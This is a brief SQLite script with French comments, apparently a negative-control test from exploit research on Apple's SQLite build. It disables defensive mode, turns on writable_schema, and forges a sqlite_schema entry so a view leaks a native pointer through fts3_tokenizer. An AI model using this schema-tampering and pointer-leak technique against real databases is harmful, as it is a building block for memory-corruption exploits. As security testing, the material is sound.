-- Controle negatif : fts3_tokenizer('simple') a 1 argument (leak fts3_tokenizer).
-- Flag FTS3-tokenizer ON (defaut du binaire Apple) -> hex(pointeur) dans pwn ; OFF -> NULL.
.dbconfig defensive off
CREATE VIEW pwn AS SELECT 1 AS z;
CREATE TABLE victim(x); INSERT INTO victim VALUES(5);
PRAGMA writable_schema=ON;
INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('table','pwn','pwn',2,'CREATE TABLE IF NOT EXISTS pwn AS SELECT hex(fts3_tokenizer(''simple'')) AS v');
